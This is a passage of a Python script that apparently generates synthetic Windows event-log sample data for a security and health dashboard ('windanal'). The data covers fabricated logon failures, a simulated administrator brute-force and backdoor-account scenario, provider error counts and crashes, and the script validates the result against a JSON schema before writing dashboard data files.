              for u, src, st, rs, lt in [("bob", "10.0.4.33", "0xC000006D", "Unknown user name or bad password", 3), ("svc_backup", "10.0.4.7", "0xC000006A", "Bad password", 3),
                                         ("guest", "198.51.100.77", "0xC0000064", "User name does not exist", 3), ("admin", "198.51.100.77", "0xC0000064", "User name does not exist", 3),
                                         ("root", "203.0.113.91", "0xC0000064", "User name does not exist", 10), ("alice", "10.0.4.21", "0xC0000234", "Account locked out", 2),
                                         ("carol", "10.0.4.52", "0xC0000071", "Password expired", 7)] * 3]
    fails.sort(key=lambda f: f["t"])
    auth = {
        "logons_hourly": {"start_utc": iso(START), "hours": HOURS, "by_type": lt_series},
        "failures": fails,
        "failures_heatmap": [[dw, h, (14 if (dw, h) == (4, 2) else rng_h)] for (dw, h, rng_h) in
                             [(dw, h, arng.randint(0, 2) + (3 if (h in (2, 3, 4) and dw >= 5) else 0)) for dw in range(7) for h in range(24)]],
        "sources": [{"src": "203.0.113.50", "success": 1, "failure": 14, "users": ["administrator"], "first_seen_utc": iso(N), "last_seen_utc": iso(N + timedelta(minutes=8)), "new_in_detection": True},
                    {"src": "10.0.4.21", "success": 310, "failure": 6, "users": ["alice"], "first_seen_utc": iso(START), "last_seen_utc": iso(END), "new_in_detection": False},
                    {"src": "198.51.100.77", "success": 0, "failure": 6, "users": ["guest", "admin"], "first_seen_utc": iso(BASELINE_END + timedelta(hours=5)), "last_seen_utc": iso(END - timedelta(hours=9)), "new_in_detection": True},
                    {"src": "203.0.113.91", "success": 0, "failure": 3, "users": ["root"], "first_seen_utc": iso(START + timedelta(days=4)), "last_seen_utc": iso(END - timedelta(days=4)), "new_in_detection": False},
                    {"src": "10.0.4.33", "success": 41, "failure": 3, "users": ["bob"], "first_seen_utc": iso(START), "last_seen_utc": iso(END - timedelta(hours=3)), "new_in_detection": False},
                    {"src": "10.0.4.7", "success": 120, "failure": 3, "users": ["svc_backup"], "first_seen_utc": iso(START), "last_seen_utc": iso(END), "new_in_detection": False},
                    {"src": "10.0.4.52", "success": 18, "failure": 0, "users": ["carol"], "first_seen_utc": iso(START + timedelta(days=1)), "last_seen_utc": iso(END - timedelta(days=1)), "new_in_detection": False},
                    {"src": "127.0.0.1", "success": 640, "failure": 0, "users": ["SYSTEM", "alice"], "first_seen_utc": iso(START), "last_seen_utc": iso(END), "new_in_detection": False},
                    {"src": "fe80::1c2b:9a7e:55d1:44f2", "success": 9, "failure": 0, "users": ["alice"], "first_seen_utc": iso(START + timedelta(days=6)), "last_seen_utc": iso(END - timedelta(days=2)), "new_in_detection": False}],
        "users": [{"user": "CORP\\alice", "logons": 312, "failures": 6, "privileged": 0, "types": {"2": 220, "5": 60, "7": 32}, "first_seen_utc": iso(START), "last_seen_utc": iso(END)},
                  {"user": "CORP\\administrator", "logons": 1, "failures": 14, "privileged": 1, "types": {"10": 1}, "first_seen_utc": iso(N), "last_seen_utc": iso(N + timedelta(minutes=8))},
                  {"user": "CORP\\svc_backup", "logons": 120, "failures": 3, "privileged": 120, "types": {"3": 100, "5": 20}, "first_seen_utc": iso(START), "last_seen_utc": iso(END)},
                  {"user": "CORP\\bob", "logons": 41, "failures": 3, "privileged": 0, "types": {"3": 35, "11": 6}, "first_seen_utc": iso(START), "last_seen_utc": iso(END - timedelta(hours=3))},
                  {"user": "CORP\\carol", "logons": 18, "failures": 3, "privileged": 0, "types": {"2": 10, "7": 8}, "first_seen_utc": iso(START + timedelta(days=1)), "last_seen_utc": iso(END - timedelta(days=1))},
                  {"user": "NT AUTHORITY\\SYSTEM", "logons": 640, "failures": 0, "privileged": 640, "types": {"5": 640}, "first_seen_utc": iso(START), "last_seen_utc": iso(END)},
                  {"user": "tempadmin", "logons": 2, "failures": 0, "privileged": 2, "types": {"2": 1, "99": 1}, "first_seen_utc": iso(local("2026-12-12", "02:30")), "last_seen_utc": iso(local("2026-12-12", "02:41"))}],
        "account_changes": [{"t": t_iso("2026-12-12", "02:27"), "kind": "user_created", "target": "tempadmin", "actor": "CORP\\administrator", "detail": "Added to Administrators at 02:28"},
                            {"t": t_iso("2026-12-12", "02:28"), "kind": "group_member_added", "target": "tempadmin", "actor": "CORP\\administrator", "detail": "Local group: Administrators"},
                            {"t": t_iso("2026-12-04", "11:05"), "kind": "password_reset", "target": "bob", "actor": "CORP\\helpdesk", "detail": None},
                            {"t": t_iso("2026-12-09", "16:40"), "kind": "account_locked", "target": "alice", "actor": None, "detail": "Locked out after 5 bad passwords"}],
    }
    # Enriched with a private RNG so the shared `rng` stream (and every other section) is unchanged.
    hrng = random.Random(8803)
    prov_specs = [  # channel, provider, crit, err, warn, days_present, new?, [(event_id, share)]
        ("System", "Microsoft-Windows-DistributedCOM", 0, 0, 120, 14, False, [(10016, 1.0)]),
        ("Application", "Application Error", 0, 9, 0, 4, False, [(1000, 1.0)]),
        ("System", "Microsoft-Windows-Kernel-Power", 2, 0, 3, 5, False, [(41, 0.4), (109, 0.3), (42, 0.3)]),
        ("System", "Service Control Manager", 0, 48, 22, 14, False, [(7000, 0.3), (7009, 0.3), (7023, 0.4)]),
        ("Application", "Application Hang", 0, 7, 0, 5, False, [(1002, 1.0)]),
        ("System", "disk", 1, 4, 6, 3, True, [(7, 0.5), (51, 0.3), (153, 0.2)]),
        ("System", "Microsoft-Windows-WHEA-Logger", 1, 0, 3, 2, True, [(17, 0.6), (1, 0.4)]),
        ("Microsoft-Windows-WindowsUpdateClient/Operational", "Microsoft-Windows-WindowsUpdateClient", 0, 14, 5, 9, False, [(20, 0.6), (25, 0.4)]),
        ("System", "Microsoft-Windows-Time-Service", 0, 6, 31, 14, False, [(134, 0.7), (36, 0.3)]),
        ("Application", ".NET Runtime", 0, 11, 0, 6, True, [(1026, 1.0)]),
        ("Application", "Windows Error Reporting", 0, 0, 25, 8, False, [(1001, 1.0)]),
        ("System", "Microsoft-Windows-Ntfs", 0, 3, 8, 4, False, [(55, 0.4), (98, 0.6)]),
        ("Application", "MsiInstaller", 0, 5, 12, 7, False, [(11708, 0.3), (1035, 0.4), (11707, 0.3)]),
        ("System", "Microsoft-Windows-GroupPolicy", 0, 18, 40, 14, False, [(1129, 0.8), (1055, 0.2)]),
        ("System", "Schannel", 0, 22, 0, 12, False, [(36871, 0.5), (36874, 0.5)]),
    ]
    for ix, nm in enumerate(["Microsoft-Windows-Winlogon", "Microsoft-Windows-AppModel-Runtime", "Microsoft-Windows-Dhcp-Client", "Microsoft-Windows-DNS-Client",
                             "Microsoft-Windows-Kernel-PnP", "Microsoft-Windows-Perflib", "VSS", "Outlook", "Chrome", "Defender", "BITS-Client", "Print",
                             "Netwtw10", "Microsoft-Windows-Bits-Client", "Microsoft-Windows-TaskScheduler", "Microsoft-Windows-Hyper-V-VmSwitch",
                             "Microsoft-Windows-Store", "Microsoft-Windows-AppXDeploymentServer", "Microsoft-Windows-CAPI2", "edgeupdate"]):
        newp = ix % 7 == 3
        prov_specs.append((hrng.choice(["System", "Application"]), nm, 0, hrng.randint(0, 6), hrng.randint(0, 14) + (1 if ix % 5 else 0),
                           hrng.randint(1, 3) if newp else hrng.randint(1, 14), newp, [(hrng.randint(100, 9999), 1.0)]))
    by_provider = []
    for ch, pn, cr, er, wa, dp, newp, ids in prov_specs:
        tot = max(1, cr + er + wa)
        first = (BASELINE_END + timedelta(hours=hrng.randint(1, 60))) if newp else (START + timedelta(hours=hrng.randint(0, 48)))
        last = END - timedelta(hours=hrng.randint(0, 30))
        by_provider.append({"channel": ch, "provider": pn, "critical": cr, "error": er, "warning": wa, "first_seen_utc": iso(first), "last_seen_utc": iso(last),
                            "days_present": dp, "new_in_detection": newp,
                            "top_event_ids": [{"event_id": eid, "count": max(1, round(tot * sh))} for eid, sh in ids]})
    crash_apps = [("OUTLOOK.EXE", "mso.dll", "0xc0000005"), ("chrome.exe", "chrome_elf.dll", "0xc0000409"), ("Teams.exe", "ntdll.dll", "0xc0000374"), ("explorer.exe", "StartMenuExperienceHost.dll", "0xc000041d")]
    crashes = [{"t": t_iso("2026-12-10", "09:%02d" % (20 + i * 25 // 60)), "kind": "crash", "app": "OUTLOOK.EXE", "module": "mso.dll", "exception": "0xc0000005"} for i in range(5)]
    for k in range(14):
        app, mod, exc = crash_apps[hrng.randrange(len(crash_apps))]
        hang = k % 4 == 0
        crashes.append({"t": iso(START + timedelta(hours=hrng.randint(12, HOURS - 2))), "kind": "hang" if hang else "crash", "app": app,
                        "module": None if hang else mod, "exception": None if hang else exc})
    crashes.sort(key=lambda c: c["t"])
    health = {
        "by_provider": by_provider,
        "crashes": crashes,
        "system_events": [{"t": iso(ut), "kind": "unexpected_shutdown", "detail": "Kernel-Power 41, BugcheckCode 0"},
                          {"t": iso(START + timedelta(days=5, hours=3)), "kind": "bugcheck", "detail": "The computer has rebooted from a bugcheck. 0x0000009f (DRIVER_POWER_STATE_FAILURE)"},
                          {"t": iso(END - timedelta(days=1, hours=7)), "kind": "disk", "detail": "The device \\Device\\Harddisk0\\DR0 has a bad block (disk 7)"},
                          {"t": iso(END - timedelta(days=1, hours=2)), "kind": "whea", "detail": "A corrected hardware error has occurred (WHEA-Logger 17, PCI Express)"},
                          {"t": iso(START + timedelta(days=8, hours=14)), "kind": "other", "detail": "The previous system shutdown was unexpected (user-mode)"}],
    }
    kpis = {"events_total": events_total, "events_critical": sum(by_lvl["critical"]), "events_error": sum(by_lvl["error"]),
            "events_warning": sum(by_lvl["warning"]), "findings": sev_ct, "programs_unique": len(progs) + 140, "destinations_unique": len(network["destinations"]) + 55,
            "sessions": sum(1 for d in days if d["active_minutes"] > 0), "uptime_pct": 41.7,
            "channels_collected": sum(1 for c in coverage_channels if c["status"] == "collected"),
            "channels_denied": sum(1 for c in coverage_channels if c["status"] == "denied"),
            "channels_disabled": sum(1 for c in coverage_channels if c["status"] == "disabled")}

    data = {
        "schema_version": 2, "generated_utc": iso(END), "generator": {"name": "windanal-sample", "version": "0.1.0"},
        "host": {"name": "DEMO-PC", "fqdn": "demo-pc.corp.example", "os_caption": "Microsoft Windows 11 Pro", "os_version": "10.0.26300",
                 "os_build": "26300", "domain": "CORP", "domain_joined": True},
        "timezone": {"id": "W. Europe Standard Time", "offsets": [{"from_utc": iso(START), "offset_minutes": OFFSET}]},
        "window": {"start_utc": iso(START), "end_utc": iso(END), "days": DAYS, "baseline_end_utc": iso(BASELINE_END)},
        "capabilities": {"elevated": True, "items": caps}, "kpis": kpis,
        "timeline": {"start_utc": iso(START), "hours": HOURS, "by_category": by_cat, "by_level": by_lvl, "markers": markers},
        "activity": activity, "programs": {"items": progs, "edges": edges}, "network": network, "services": services,
        "persistence": persistence, "auth": auth, "health": health,
        "coverage": {"channels": coverage_channels, "gaps": gaps}, "findings": findings, "events": events,
    }
    from windanal.detect.rule_docs import load_glossary, load_rule_docs
    data["rules"] = load_rule_docs()
    data["glossary"] = load_glossary()
    data["event_details"] = {e["key"]: detail_for(ev.by_key[e["key"]]) for f in findings for e in f["evidence"] if e["type"] == "event"}
    data["process_trees"] = trees
    data["summary"] = sample_summary(data)

    # ---- validate -------------------------------------------------------------------------
    import jsonschema
    schema = json.loads(SCHEMA.read_text(encoding="utf-8"))
    errs = sorted(jsonschema.Draft202012Validator(schema).iter_errors(data), key=lambda e: list(e.path))
    keys = {f"{events['dicts']['channel'][c]}#{r}" for c, r in zip(cols["channel"], cols["record_id"], strict=True)}
    if len(keys) != len(rows):
        errs.append(Exception("duplicate event keys"))
    for f in findings:
        for e in f["evidence"]:
            if e["type"] == "event" and e["key"] not in keys:
                errs.append(Exception(f"{f['id']} evidence {e['key']} not in events"))
    for k, v in cols.items():
        if len(v) != len(rows):
            errs.append(Exception(f"column {k} length"))
    if errs:
        for e in errs[:20]:
            print("INVALID:", getattr(e, "message", e), list(getattr(e, "path", [])), file=sys.stderr)
        sys.exit(1)

    text = json.dumps(data, ensure_ascii=False, separators=(",", ":"))
    (out / "dashboard_data.json").write_text(text, encoding="utf-8", newline="\n")
    (out / "dashboard_data.js").write_text("window.WINDANAL_DATA = " + text + ";\n", encoding="utf-8", newline="\n")
    print(f"OK: {len(rows)} event rows, {len(findings)} findings, total events {events_total}, written to {out}")


if __name__ == "__main__":
    main()
